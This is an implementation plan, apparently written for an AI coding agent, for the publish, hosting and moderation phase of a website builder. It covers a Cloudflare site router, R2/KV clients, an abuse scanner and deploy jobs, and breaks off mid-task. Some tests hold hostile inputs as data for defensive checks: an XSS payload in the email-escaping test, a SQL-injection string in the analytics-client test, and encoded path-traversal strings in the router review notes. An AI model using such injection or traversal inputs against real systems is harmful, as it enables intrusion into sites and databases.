# Phase 3 — Publish, Hosting and Safety Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A user clicks Publish and their project goes live at `<sub>.vbsite.app` (or their own domain on paid plans) after a production build and a safety scan. Free sites carry the badge and a strict CSP, and admins can review, block and ban.

**Architecture:** `apps/web` validates the publish request and queues a `deploy.build` job. `apps/worker` builds the site with `@vb/bundler` in production mode against node_modules baked into the worker image, scans it with `@vb/abuse`, uploads files to R2 and writes host entries to KV through `@vb/cloudflare`. `apps/site-router` is a Cloudflare Worker that maps each hostname to a KV entry and serves files from R2. It also injects the badge and CSP for free sites and counts visits in Analytics Engine. Custom domains use Cloudflare for SaaS custom hostnames, and a polling job watches them.

**Tech Stack:** TypeScript (strict), Drizzle + Postgres, pg-boss, esbuild (native) + `@tailwindcss/node` + `@tailwindcss/oxide`, `aws4fetch` (R2 S3 API), Cloudflare REST API (KV, custom hostnames, Analytics Engine SQL), Cloudflare Workers (`HTMLRewriter`, R2/KV/Analytics Engine bindings), Wrangler 4, `@cloudflare/vitest-pool-workers`, Claude Haiku 5.5 (`claude-haiku-5-5`) with structured outputs, Cloudflare Turnstile, `disposable-email-domains`, Next.js 16 route handlers, Vitest, PGlite.

**Spec:** `docs/superpowers/specs/2026-12-13-virtuosobuild-design.md` (sections 5.1, 7.6, 8.6, 8.8, 8.9, 8.10, 12, 13, 17). Read it before Task 1.

## Global Constraints

- Free-site root domain is `SITES_ROOT_DOMAIN` (`vbsite.app` in production). Never hard-code `vbsite.app` in app code. Tests use `vbsite.test`.
- Preview host is `preview.<SITES_ROOT_DOMAIN>`. Frame file R2 key is `_preview/frame.html`.
- R2 bucket for sites: `vb-sites`. Deploy prefix is `sites/{siteId}/{deployId}` (no trailing slash). Objects live at `{prefix}/{path}`.
- KV namespace binding `HOSTS`. Key is the lowercase hostname without a trailing dot. Value is JSON `HostEntry` (spec 8.9).
- Analytics Engine dataset `vb_visits`, binding `VISITS`. Point: `blobs: [siteId, country]`, `indexes: [siteId]`.
- Cache headers: hashed files under `assets/` get `public, max-age=31536000, immutable`. `index.html` and any other `.html` get `no-cache`. Other public files get `public, max-age=3600`.
- Subdomain regex: `^[a-z0-9](?:[a-z0-9-]{1,30}[a-z0-9])$`.
- Badge HTML and free-plan CSP string are copied verbatim from spec 12.2. `{{host}}` is replaced with `encodeURIComponent(hostname)`.
- Status page codes: missing host → 404, `blocked` → 451, `held` → 503 with `Retry-After: 3600`, `sleeping` → 503.
- Classifier model: `claude-haiku-5-5`, `max_tokens: 1024`, `output_config: { effort: 'low', format: { type: 'json_schema', schema } }`. Page text is cut to 20,000 characters.
- Signup limits: 3 signups per IP hash per 24 hours (`signup:ip:{hash}`). Reports: 5 per IP hash per 24 hours (`report:ip:{hash}`). Auto-hold at 3 distinct reporter IP hashes within 24 hours, free plan only.
- `domains.poll` runs every 2 minutes. A domain pending for more than 72 hours becomes `failed`.
- `sites.sleep` runs daily at 03:17 UTC. A free site with zero visits in 30 days and `created_at` more than 30 days ago goes to `sleeping`.
- Every Cloudflare REST/S3 call goes through an injected `fetchImpl`. No test touches the network.
- No secrets in the repo. Wrangler secrets and GitHub Action secrets only.
- Job names come from `JOBS` (spec 8.10). This phase moves `JOBS` to `@vb/shared` (Task 1) so `apps/web` can import it. `apps/worker/src/jobs/names.ts` re-exports it.

## Review Focus

1. **Hostname case and trailing dots.** Visitors and users type `WWW.Example.com.`. The router lowercases the Host header and strips one trailing dot before the KV lookup. The domain API stores hostnames the same way. Tests: Task 12 (`serves site for uppercase host with trailing dot`), Task 17 (`normalizes hostname before insert`).
2. **An older deploy finishing after a newer one.** Two quick publishes queue two deploys. If deploy B (newer version) goes live first and deploy A finishes later, A must not replace B. `activateDeploy` only activates a deploy whose `created_at` is later than the current live deploy's. Otherwise it marks it `superseded`. Test: Task 4 (`does not replace a newer live deploy`).
3. **Library code tripping the scanner.** A production bundle includes React and other allowlisted libraries. The plain template must scan as `allow` with zero `high` findings, or every free publish gets held. Test: Task 9 (`template project publishes as allow`).
4. **Path traversal in the router.** `/%2e%2e/other-site/index.html` or `/..%2f..%2fx` must never read outside the deploy prefix. Expected: 400. Test: Task 12 (`rejects encoded dot-dot paths`).
5. **Plan changes after publish.** When a workspace goes from paid to free, its KV entries must switch to `plan: 'free'` so the badge and CSP come back. Removing custom domains must delete their KV keys. Task 4 provides `syncWorkspaceSites`, and Phase 2's `downgradeToFree` must call it (see Task 4, Step 7). Test: Task 4 (`syncWorkspaceSites rewrites plan in every host entry`).

---

## File Structure

```
packages/shared/src/jobs.ts                       JOBS constant (moved from worker)
packages/db/src/schema/sites.ts                   sites, deploys, custom_domains, abuse_reports, moderation_actions
packages/db/src/schema/auth.ts                    + user.banned_at
packages/cloudflare/src/
  config.ts            CfConfig, HostEntry types
  r2.ts                createR2(cfg, fetchImpl)             (aws4fetch signing)
  kv.ts                createKv(cfg, fetchImpl)
  custom-hostnames.ts  createCustomHostnames(cfg, fetchImpl)
  analytics.ts         createAnalytics(cfg, fetchImpl)
  index.ts             createCf(cfg, fetchImpl) + re-exports
  hosting.ts           siteHostnames, hostEntryFor, syncSiteHosts, syncWorkspaceSites, activateDeploy
packages/bundler/src/production.ts                production mode (hashed assets, html rewrite)
packages/template/src/npm-url.ts                  npmUrl(), IMPORT_SUBPATHS, previewImportMap base switch
packages/template/scripts/gen-build-deps.ts       writes apps/worker/build-deps/package.json
packages/template/scripts/mirror-npm.ts           builds + uploads allowlist ESM to vb-cdn
packages/abuse/src/
  brands.ts            BRANDS
  text.ts              extractText()
  static-scan.ts       staticScan()
  classify.ts          classify()
  verdict.ts           decideVerdict(), scanDeploy()
  signup.ts            checkSignup(), isDisposableEmail()
  index.ts
packages/email/src/templates.ts                   + deployHeld, deployBlocked, domainActive, adminHeldAlert
apps/worker/
  Dockerfile
  build-deps/package.json                         generated, committed
  src/build/tailwind.ts                           compileTailwind()
  src/build/html.ts                               applyMeta()
  src/build/upload.ts                             uploadDeploy(), contentTypeFor(), cacheControlFor()
  src/jobs/deploy-build.ts                        runDeployBuild()
  src/jobs/domains-poll.ts                        runDomainsPoll()
  src/jobs/sites-sleep.ts                         runSitesSleep()
  src/deps.ts                                     WorkerDeps + cf, model, bundler, env
apps/site-router/
  wrangler.jsonc
  src/index.ts          export default { fetch }
  src/env.ts            Env type
  src/handler.ts        handleRequest()
  src/paths.ts          normalizeHost(), resolvePath()
  src/pages.ts          statusPage()
  src/badge.ts          BADGE_HTML, injectBadge()
  src/csp.ts            FREE_CSP
  test/*.test.ts
apps/web/src/
  server/queue.ts                                 getBoss()
  server/ip.ts                                    clientIp(), hashIp()
  server/turnstile.ts                             verifyTurnstile()
  server/sites/subdomain.ts                       RESERVED_SUBDOMAINS, validateSubdomain()
  server/sites/publish.ts                         publishProject()
  server/sites/domains.ts                         normalizeHostname(), addDomain(), removeDomain()
  server/moderation/reports.ts                    createReport(), maybeAutoHold()
  server/moderation/actions.ts                    approveDeploy(), blockSite(), unblockSite()
  app/api/projects/[projectId]/publish/route.ts
  app/api/deploys/[deployId]/route.ts
  app/api/sites/[siteId]/domains/route.ts
  app/api/sites/[siteId]/domains/[domainId]/route.ts
  app/api/reports/route.ts
  app/api/admin/moderation/.../route.ts
  app/report/page.tsx
  app/admin/moderation/page.tsx
  components/publish/publish-dialog.tsx, use-deploy-status.ts
  components/domains/domains-panel.tsx
.github/workflows/deploy-site-router.yml
docs/ops/public-suffix-list.md
```

---

### Task 1: Sites schema, `user.banned_at`, and shared `JOBS`

**Files:**
- Create: `packages/db/src/schema/sites.ts`
- Modify: `packages/db/src/schema/auth.ts`, `packages/db/src/schema/index.ts`
- Create: `packages/shared/src/jobs.ts`; Modify: `packages/shared/src/index.ts`, `apps/worker/src/jobs/names.ts`
- Generate: `packages/db/drizzle/00XX_sites.sql`
- Test: `packages/db/src/schema/sites.test.ts`

**Interfaces:**
- Consumes: `createTestDb`, `newId` (`@vb/db`); `projects`, `workspaces`, `user`, `project_versions` tables from earlier phases.
- Produces: Drizzle tables `sites`, `deploys`, `customDomains`, `abuseReports`, `moderationActions` with the exact columns from spec 7.6; `user.bannedAt`. Types `SiteStatus`, `DeployStatus`, `DomainStatus`, `ReportReason`, `ModerationAction` (string unions from spec 7.6), exported from `@vb/db`. `JOBS` exported from `@vb/shared`.

- [ ] **Step 1: Write the failing test**

```ts
// packages/db/src/schema/sites.test.ts
import { describe, it, expect } from 'vitest';
import { createTestDb, newId, schema } from '@vb/db';
import { seedProjectWithVersion as seedProject } from '@vb/db/testing'; // Phase 1 (spec 21.1): returns { userId, workspaceId, projectId, versionId }

describe('sites schema', () => {
  it('enforces unique subdomain', async () => {
    const db = await createTestDb();
    const a = await seedProject(db); const b = await seedProject(db);
    await db.insert(schema.sites).values({ id: newId(), projectId: a.projectId, workspaceId: a.workspaceId, subdomain: 'acme', status: 'draft' });
    await expect(db.insert(schema.sites).values({ id: newId(), projectId: b.projectId, workspaceId: b.workspaceId, subdomain: 'acme', status: 'draft' })).rejects.toThrow();
  });
  it('enforces one site per project', async () => {
    const db = await createTestDb(); const a = await seedProject(db);
    await db.insert(schema.sites).values({ id: newId(), projectId: a.projectId, workspaceId: a.workspaceId, subdomain: 'one', status: 'draft' });
    await expect(db.insert(schema.sites).values({ id: newId(), projectId: a.projectId, workspaceId: a.workspaceId, subdomain: 'two', status: 'draft' })).rejects.toThrow();
  });
  it('enforces unique custom hostname and stores banned_at', async () => {
    const db = await createTestDb(); const a = await seedProject(db);
    const siteId = newId();
    await db.insert(schema.sites).values({ id: siteId, projectId: a.projectId, workspaceId: a.workspaceId, subdomain: 'x1', status: 'live' });
    await db.insert(schema.customDomains).values({ id: newId(), siteId, hostname: 'www.example.com', status: 'pending' });
    await expect(db.insert(schema.customDomains).values({ id: newId(), siteId, hostname: 'www.example.com', status: 'pending' })).rejects.toThrow();
    const [u] = await db.select().from(schema.user);
    expect(u.bannedAt).toBeNull();
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pnpm --filter @vb/db test sites.test.ts`
Expected: FAIL, `schema.sites` is undefined.

- [ ] **Step 3: Implement the tables in `packages/db/src/schema/sites.ts`** with the columns, foreign keys, and unique constraints from spec 7.6. Add `bannedAt: timestamp('banned_at', { withTimezone: true })` to `user`. Add indexes `deploys_site_id_created_at_idx` (`site_id`, `created_at desc`), `abuse_reports_site_id_created_at_idx`, and `custom_domains_status_idx`. Move `JOBS` to `packages/shared/src/jobs.ts`, verbatim from spec 8.10. `apps/worker/src/jobs/names.ts` becomes `export { JOBS } from '@vb/shared';`.

- [ ] **Step 4: Generate the migration and run tests**

Run: `pnpm --filter @vb/db generate && pnpm --filter @vb/db test sites.test.ts && pnpm turbo typecheck`
Expected: a new SQL file in `packages/db/drizzle/`, 3 tests PASS, typecheck clean.

- [ ] **Step 5: Commit**

```bash
git add packages/db packages/shared apps/worker/src/jobs/names.ts
git commit -m "feat(db): add sites, deploys, custom domains, abuse tables and user.banned_at"
```

---

### Task 2: `@vb/cloudflare` REST and R2 clients

**Files:**
- Create: `packages/cloudflare/{package.json,tsconfig.json}`, `src/config.ts`, `src/r2.ts`, `src/kv.ts`, `src/custom-hostnames.ts`, `src/analytics.ts`, `src/index.ts`
- Test: `packages/cloudflare/src/{r2,kv,custom-hostnames,analytics}.test.ts`, `test/fake-fetch.ts`

**Interfaces:**
- Consumes: `PlanId` (`@vb/shared`).
- Produces: `createCf(cfg, fetchImpl?)` with the exact shape from spec 8.9. `CfConfig`, `HostEntry`. Test helper `fakeFetch(routes: Record<string, (req: Request) => Response | Promise<Response>>): { fetch: typeof fetch; calls: Request[] }`, where a route key is `"<METHOD> <url-without-query>"`.

Endpoints (base `https://api.cloudflare.com/client/v4`):
- KV put: `PUT /accounts/{accountId}/storage/kv/namespaces/{kvHostsNamespaceId}/values/{encodeURIComponent(hostname)}`, body `JSON.stringify(entry)`, `content-type: application/json`. Delete: same path, `DELETE`. A 404 on delete counts as success.
- Custom hostname create: `POST /zones/{zoneId}/custom_hostnames` body `{ hostname, ssl: { method: 'http', type: 'dv', settings: { min_tls_version: '1.2' } } }`. Get: `GET /zones/{zoneId}/custom_hostnames/{id}`. Delete: `DELETE /zones/{zoneId}/custom_hostnames/{id}` (404 counts as success).
- Status mapping in `get`: `active` when `result.status === 'active' && result.ssl.status === 'active'`. `failed` when `result.status` is `moved`, `deleted` or `blocked`, or `result.ssl.status` is `validation_timed_out` or `issuance_timed_out`. Otherwise `pending`. `verification` is `{ ownership: result.ownership_verification ?? null, ssl: result.ssl?.validation_records ?? [] }`.
- Analytics: `POST /accounts/{accountId}/analytics_engine/sql`, body is SQL text: `SELECT blob1 AS site_id, SUM(_sample_interval) AS visits FROM vb_visits WHERE timestamp > toDateTime('<YYYY-MM-DD HH:MM:SS>') AND blob1 IN ('<id>', …) GROUP BY blob1 FORMAT JSON`. Every site ID must match `/^[0-9a-f-]{36}$/` before it goes into the SQL, or the call throws `Error('invalid site id')`. IDs missing from the result map to `0`. Batches of 100 IDs.
- R2: S3 API at `https://{accountId}.r2.cloudflarestorage.com/{r2Bucket}/{key}`, signed with `aws4fetch` `AwsClient({ accessKeyId, secretAccessKey, service: 's3', region: 'auto' })`. Call `client.sign(url, init)`, then pass the result to `fetchImpl`. `putObject` sends `PUT` with `content-type` and `cache-control`. `deletePrefix` lists with `GET ?list-type=2&prefix=<prefix>/&continuation-token=…`, pulls `<Key>` values with a regex, and deletes each with `DELETE`, 8 at a time.
- Any non-2xx response (other than the 404 cases above) throws `CfError(status, bodyText)`.

- [ ] **Step 1: Write the failing tests** (one file per client; key cases below)

```ts
// kv.test.ts
it('puts host entry as JSON under lowercase hostname key', async () => {
  const f = fakeFetch({ 'PUT https://api.cloudflare.com/client/v4/accounts/acc/storage/kv/namespaces/ns/values/www.example.com': () => Response.json({ success: true }) });
  const cf = createCf(CFG, f.fetch);
  await cf.kv.putHost('www.example.com', { siteId: 's1', deployPrefix: 'sites/s1/d1', plan: 'free', status: 'live' });
  expect(await f.calls[0].json()).toEqual({ siteId: 's1', deployPrefix: 'sites/s1/d1', plan: 'free', status: 'live' });
  expect(f.calls[0].headers.get('authorization')).toBe('Bearer tok');
});
it('treats 404 on deleteHost as success', async () => { /* route returns 404; expect resolves */ });

// custom-hostnames.test.ts
it.each([
  [{ status: 'active', ssl: { status: 'active' } }, 'active'],
  [{ status: 'pending', ssl: { status: 'pending_validation' } }, 'pending'],
  [{ status: 'active', ssl: { status: 'validation_timed_out' } }, 'failed'],
  [{ status: 'moved', ssl: { status: 'active' } }, 'failed'],
])('maps %j to %s', async (result, expected) => { /* GET returns { success: true, result } */ });
it('creates with http dv ssl', async () => { /* assert request body ssl.method === 'http' && ssl.type === 'dv'; returns { id } */ });

// analytics.test.ts
it('returns visits per site and zero for missing', async () => {
  // fake returns { data: [{ site_id: A, visits: '12' }] } ; expect { [A]: 12, [B]: 0 }
});
it('rejects ids that are not UUIDs', async () => {
  await expect(cf.analytics.visitsSince(["x' OR 1=1 --"], new Date())).rejects.toThrow('invalid site id');
});

// r2.test.ts
it('signs and puts object with cache-control', async () => {
  // route 'PUT https://acc.r2.cloudflarestorage.com/vb-sites/sites/s1/d1/index.html'
  // expect authorization header starts with 'AWS4-HMAC-SHA256' and cache-control 'no-cache'
});
it('deletePrefix lists all pages then deletes every key', async () => {
  // first list returns IsTruncated true + NextContinuationToken, second returns rest; expect 3 DELETE calls
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/cloudflare test`
Expected: FAIL, module not found.

- [ ] **Step 3: Implement the four clients and `createCf`** to the signatures above. Add `aws4fetch` as a dependency.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/cloudflare test`
Expected: all PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/cloudflare pnpm-lock.yaml
git commit -m "feat(cloudflare): add R2, KV, custom hostname and analytics clients"
```

---

### Task 3: Email templates for publishing and domains

**Files:**
- Modify: `packages/email/src/templates.ts`
- Test: `packages/email/src/templates.test.ts`

**Interfaces:**
- Produces, added to `templates`:
  - `deployHeld(args: { projectName: string; url: string }): { subject; html }` — subject `Your site is under review`
  - `deployBlocked(args: { projectName: string }): { subject; html }` — subject `Your site was not published`
  - `domainActive(args: { hostname: string }): { subject; html }` — subject `` `${hostname} is live` ``
  - `adminHeldAlert(args: { siteId: string; subdomain: string; reasons: string[]; reviewUrl: string }): { subject; html }` — subject `` `[VB moderation] held: ${subdomain}` ``

- [ ] **Step 1: Write the failing test**

```ts
it('escapes user text in templates', () => {
  const t = templates.deployHeld({ projectName: '<img src=x onerror=alert(1)>', url: 'https://virtuosobuild.com/p/1' });
  expect(t.subject).toBe('Your site is under review');
  expect(t.html).not.toContain('<img src=x');
  expect(t.html).toContain('&lt;img');
});
it('names hostname in domainActive subject', () => {
  expect(templates.domainActive({ hostname: 'www.a.com' }).subject).toBe('www.a.com is live');
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pnpm --filter @vb/email test templates.test.ts`
Expected: FAIL, `templates.deployHeld` is not a function.

- [ ] **Step 3: Implement the four templates** with the existing `escapeHtml` helper from Phase 0 (add it to `templates.ts` if it is missing).

- [ ] **Step 4: Run test to verify it passes**

Run: `pnpm --filter @vb/email test templates.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/email
git commit -m "feat(email): add publish, moderation and domain templates"
```

---

### Task 4: Hosting operations (`hostEntryFor`, `syncSiteHosts`, `activateDeploy`)

**Files:**
- Create: `packages/cloudflare/src/hosting.ts`
- Modify: `packages/cloudflare/src/index.ts`, `packages/cloudflare/package.json` (adds `@vb/db` dependency)
- Test: `packages/cloudflare/src/hosting.test.ts`

**Interfaces:**
- Consumes: Task 1 tables, Task 2 `createCf`, `fakeFetch`.
- Produces:
  - `type Cf = ReturnType<typeof createCf>`
  - `siteHostnames(db: Db, siteId: string, rootDomain: string): Promise<string[]>` — `<subdomain>.<rootDomain>` plus every `custom_domains.hostname` with `status = 'active'`.
  - `hostEntryFor(site: { id: string; status: SiteStatus }, liveDeploy: { r2Prefix: string } | null, plan: PlanId): HostEntry | null` — `null` when status is `draft` or `unpublished`, or when status is `live` with no live deploy. Status maps to itself for `live | held | blocked | sleeping`. `deployPrefix` is `''` when there is no live deploy (held/blocked first publish).
  - `syncSiteHosts(db: Db, cf: Cf, siteId: string, rootDomain: string): Promise<void>` — writes `putHost` for every hostname, or `deleteHost` for each when `hostEntryFor` is `null`.
  - `syncWorkspaceSites(db: Db, cf: Cf, workspaceId: string, rootDomain: string): Promise<void>` — `syncSiteHosts` for every site in the workspace.
  - `activateDeploy(db: Db, cf: Cf, deployId: string, rootDomain: string): Promise<'activated' | 'superseded'>` — inside one transaction, with a `SELECT … FOR UPDATE` on the site row: if the site has a live deploy whose `created_at` is later than this deploy's, set this deploy to `superseded` and return `'superseded'`. Otherwise set the old live deploy to `superseded`, this deploy to `live` with `finished_at = now()`, and the site to `live_deploy_id = deployId, status = 'live'`. After commit, call `syncSiteHosts` and return `'activated'`.

- [ ] **Step 1: Write the failing tests**

```ts
it('hostEntryFor returns null for draft and unpublished', () => {
  expect(hostEntryFor({ id: 's', status: 'draft' }, null, 'free')).toBeNull();
  expect(hostEntryFor({ id: 's', status: 'unpublished' }, { r2Prefix: 'sites/s/d' }, 'pro')).toBeNull();
});
it('activates and writes KV for subdomain and active custom domains only', async () => {
  // seed site 'acme' + live? no; deploy d1 status 'scanning'; custom domains: www.a.com active, b.com pending
  const r = await activateDeploy(db, cf, d1, 'vbsite.test');
  expect(r).toBe('activated');
  expect(keysPut(f.calls)).toEqual(['acme.vbsite.test', 'www.a.com']);
  expect(lastEntry(f.calls)).toMatchObject({ status: 'live', deployPrefix: `sites/${siteId}/${d1}`, plan: 'free' });
});
it('does not replace a newer live deploy', async () => {
  // dA created at t0, dB created at t1 > t0; activate dB first, then dA
  await activateDeploy(db, cf, dB, 'vbsite.test');
  expect(await activateDeploy(db, cf, dA, 'vbsite.test')).toBe('superseded');
  const site = await getSite(db, siteId);
  expect(site.liveDeployId).toBe(dB);
});
it('marks previous live deploy superseded', async () => { /* activate d1 then newer d2; d1.status === 'superseded' */ });
it('syncWorkspaceSites rewrites plan in every host entry', async () => {
  // two live sites on a 'pro' workspace; update workspace plan to 'free'; call syncWorkspaceSites
  // expect every PUT body to have plan 'free'
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/cloudflare test hosting.test.ts`
Expected: FAIL, functions not exported.

- [ ] **Step 3: Implement `hosting.ts`** to the interface above. Read `plan` from `workspaces` through `sites.workspace_id`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/cloudflare test`
Expected: all PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/cloudflare
git commit -m "feat(cloudflare): add site host sync and deploy activation"
```

- [ ] **Step 6: Wire plan changes.** In Phase 2's `downgradeToFree` (`packages/billing/src/downgrade.ts`) and in the Stripe `customer.subscription.updated` handler, call `syncWorkspaceSites(db, cf, workspaceId, env.SITES_ROOT_DOMAIN)` after the plan column changes. Pass `cf` in through the existing deps object. In `downgradeToFree`, also call `cf.customHostnames.delete` for each custom domain and set its status to `removed` before syncing. Add a test to the existing downgrade test file: `downgrade removes custom domain KV keys and sets plan free on remaining host`.

Run: `pnpm --filter @vb/billing test downgrade`
Expected: PASS.

- [ ] **Step 7: Commit**

```bash
git add packages/billing apps/web
git commit -m "feat(billing): sync site hosts on plan change"
```

---

### Task 5: Production bundling, worker build image and generated build deps

**Files:**
- Create: `packages/bundler/src/production.ts`; Modify: `packages/bundler/src/index.ts`
- Create: `packages/template/scripts/gen-build-deps.ts`, `apps/worker/build-deps/package.json` (generated)
- Modify: `apps/worker/Dockerfile` (installs the build deps into `/opt/vb-build-deps`), `deploy/ovh/settings.env` (`VB_BUILD_DEPS_DIR=/opt/vb-build-deps/node_modules`)
- Test: `packages/bundler/src/production.test.ts`, `packages/template/scripts/gen-build-deps.test.ts`

**Interfaces:**
- Consumes: `createBundler`, `BundleInput`, `BundleOutput` (spec 8.6); `TEMPLATE_FILES`, `DEPENDENCIES` (`@vb/template`).
- Produces:
  - `createBundler(esbuild, { compileCss, nodePaths?: string[] })` — `nodePaths` is passed to esbuild in `production` mode only. This is a small addition to spec 8.6.
  - Production `BundleOutput`: `js` = the entry chunk text, `css` = compiled CSS text, `html` = the rewritten `index.html`, `assets` = every file to upload other than `index.html`, keyed by path. That means `assets/main-<hash>.js`, `assets/index-<hash>.css`, and every `public/<x>` file copied to `<x>`.
  - `buildDepsPackageJson(): { name: 'vb-build-deps'; private: true; dependencies: Record<string, string> }` — `DEPENDENCIES` except `@vb/sdk` (added in Phase 4), plus `tailwindcss`, `@tailwindcss/node` and `@tailwindcss/oxide` pinned to the versions in the root lockfile.

Production esbuild options: `bundle: true, format: 'esm', platform: 'browser', target: 'es2022', minify: true, splitting: false, write: false, outdir: 'dist', entryNames: 'assets/[name]-[hash]', jsx: 'automatic', define: input.defines, nodePaths`. The entry is `src/main.tsx`, loaded through the same virtual-files plugin preview mode uses. In production mode bare imports are not marked external. CSS hash is the first 8 hex characters of the sha256 of the CSS text.

HTML rewrite (`rewriteIndexHtml(html, jsPath, cssPath)`): replace the tag matching `/<script[^>]*src="\/src\/main\.tsx"[^>]*><\/script>/` with `<script type="module" src="/${jsPath}"></script>`. Insert `<link rel="stylesheet" href="/${cssPath}">` before `</head>`. Throw `Error('index.html has no /src/main.tsx script')` when no tag matches.

- [ ] **Step 1: Write the failing tests**

```ts
// production.test.ts — uses native esbuild and this package's devDependency react/react-dom
import * as esbuild from 'esbuild';
import { TEMPLATE_FILES } from '@vb/template';
const bundler = createBundler(esbuild, { compileCss: async () => '.x{color:red}', nodePaths: [path.resolve(__dirname, '../node_modules')] });

it('bundles the template with hashed asset names and no bare imports left', async () => {
  const out = await bundler.bundle({ files: TEMPLATE_FILES, mode: 'production', defines: { __VB_APP_ID__: '"p1"', __VB_DATA_URL__: '"https://data.test"' } });
  expect(out.ok).toBe(true);
  const names = Object.keys(out.assets);
  expect(names.some((n) => /^assets\/main-[A-Z0-9]+\.js$/i.test(n))).toBe(true);
  expect(names.some((n) => /^assets\/index-[0-9a-f]{8}\.css$/.test(n))).toBe(true);
  expect(out.js).not.toMatch(/from\s*["']react["']/);
  expect(out.html).toMatch(/<script type="module" src="\/assets\/main-[^"]+\.js"><\/script>/);
  expect(out.html).toMatch(/<link rel="stylesheet" href="\/assets\/index-[0-9a-f]{8}\.css">\s*<\/head>/);
});
it('copies public files to the site root', async () => {
  const out = await bundler.bundle({ files: { ...TEMPLATE_FILES, 'public/robots.txt': 'User-agent: *' }, mode: 'production', defines: DEFS });
  expect(new TextDecoder().decode(out.assets['robots.txt'])).toBe('User-agent: *');
});
it('returns ok false with file and line on a syntax error', async () => {
  const out = await bundler.bundle({ files: { ...TEMPLATE_FILES, 'src/App.tsx': 'export default (' }, mode: 'production', defines: DEFS });
  expect(out.ok).toBe(false);
  expect(out.errors[0]).toMatchObject({ path: 'src/App.tsx', line: 1 });
});

// gen-build-deps.test.ts
it('committed build-deps package.json matches the generator', () => {
  const committed = JSON.parse(readFileSync('../../apps/worker/build-deps/package.json', 'utf8'));
  expect(committed).toEqual(buildDepsPackageJson());
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/bundler test production.test.ts && pnpm --filter @vb/template test gen-build-deps`
Expected: FAIL.

- [ ] **Step 3: Implement production mode** in `production.ts` and branch on `input.mode` in `createBundler`. Implement `gen-build-deps.ts` (script entry writes the JSON with 2-space indent and a trailing newline). Add the package.json script `"gen:build-deps": "tsx scripts/gen-build-deps.ts"`.

- [ ] **Step 4: Generate the build deps and write the Dockerfile**

Run: `pnpm --filter @vb/template gen:build-deps`
Expected: `apps/worker/build-deps/package.json` is written.

`apps/worker/Dockerfile` stages:
1. `FROM node:24-slim AS deps` → `WORKDIR /opt/vb-build-deps` → copy `apps/worker/build-deps/package.json` → `npm install --omit=dev --no-audit --no-fund`.
2. `FROM node:24-slim AS build` → `corepack enable` → copy the repo → `pnpm install --frozen-lockfile` → `pnpm turbo build --filter @vb/worker...` → `pnpm deploy --filter @vb/worker --prod /out`.
3. `FROM node:24-slim` → copy `/opt/vb-build-deps` and `/out` → `ENV VB_BUILD_DEPS_DIR=/opt/vb-build-deps/node_modules` → `CMD ["node", "dist/index.js"]`.

- [ ] **Step 5: Run tests and the image build**

Run: `pnpm --filter @vb/bundler test && pnpm --filter @vb/template test && docker build -f apps/worker/Dockerfile -t vb-worker:test .`
Expected: tests PASS. The image builds (skip the docker step when Docker is not available and note it in the task report).

- [ ] **Step 6: Commit**

```bash
git add packages/bundler packages/template apps/worker/build-deps apps/worker/Dockerfile deploy/ovh/settings.env
git commit -m "feat(bundler): add production mode and worker build image with allowlisted deps"
```

---

### Task 6: Worker build helpers (Tailwind, meta tags, upload)

**Files:**
- Create: `apps/worker/src/build/tailwind.ts`, `apps/worker/src/build/html.ts`, `apps/worker/src/build/upload.ts`
- Test: `apps/worker/src/build/{tailwind,html,upload}.test.ts`

**Interfaces:**
- Consumes: `Cf` (Task 4), `BundleOutput`.
- Produces:
  - `compileTailwind(files: FileMap, baseDir: string): Promise<string>` — candidates come from `new Scanner({}).scanFiles([...])` (`@tailwindcss/oxide`) over every file ending in `.tsx`, `.ts`, `.jsx`, `.js` or `.html`, passed as `{ content, extension }`. CSS comes from `compile(files['src/index.css'], { base: baseDir, onDependency: () => {} })` (`@tailwindcss/node`), then `compiler.build(candidates)`, then `optimize(css, { minify: true }).code`.
  - `applyMeta(html: string, config: { meta?: { title?: string; description?: string; ogImage?: string; favicon?: string } }): string` — sets `<title>`, `<meta name="description">`, `og:title`, `og:description`, `og:image`, and `<link rel="icon">` (an emoji favicon becomes an SVG data URL: `data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>EMOJI</text></svg>`, URL-encoded). All values are HTML-escaped. Existing tags with the same name are replaced, not doubled.
  - `contentTypeFor(path: string): string` — html, js (`text/javascript; charset=utf-8`), css, json, svg, png, jpg/jpeg, gif, webp, avif, ico, woff, woff2, txt, xml, map; anything else `application/octet-stream`.
  - `cacheControlFor(path: string): string` — rules from Global Constraints.
  - `uploadDeploy(cf: Cf, prefix: string, out: { html: string; assets: Record<string, Uint8Array> }): Promise<number>` — uploads `index.html` plus every asset, 8 at a time. Returns the file count.
  - Binary `public/` files (Phase 1.5, spec 26.4): `BundleOutput.assets` already holds them as bytes, decoded from their `base64:` project content by `collectPublicAssets`, with the `public/` prefix removed (`public/logo.png` → `logo.png`). Upload them as they are, never as text. `contentTypeFor` must give `image/png`, `image/jpeg`, `image/webp`, `image/svg+xml` and `image/x-icon` for them.

- [ ] **Step 1: Write the failing tests**

```ts
it('compiles only used utilities', async () => {
  const css = await compileTailwind({ 'src/index.css': '@import "tailwindcss";', 'src/App.tsx': '<div className="p-4 text-red-500" />' }, BUILD_DEPS_BASE);
  expect(css).toContain('.p-4');
  expect(css).not.toContain('.p-96');
});
it('applyMeta escapes and replaces existing title', () => {
  const out = applyMeta('<html><head><title>Old</title></head><body></body></html>', { meta: { title: 'A & "B"', description: '<x>' } });
  expect(out.match(/<title>/g)).toHaveLength(1);
  expect(out).toContain('<title>A &amp; &quot;B&quot;</title>');
  expect(out).toContain('content="&lt;x&gt;"');
});
it.each([
  ['index.html', 'no-cache'], ['about/index.html', 'no-cache'],
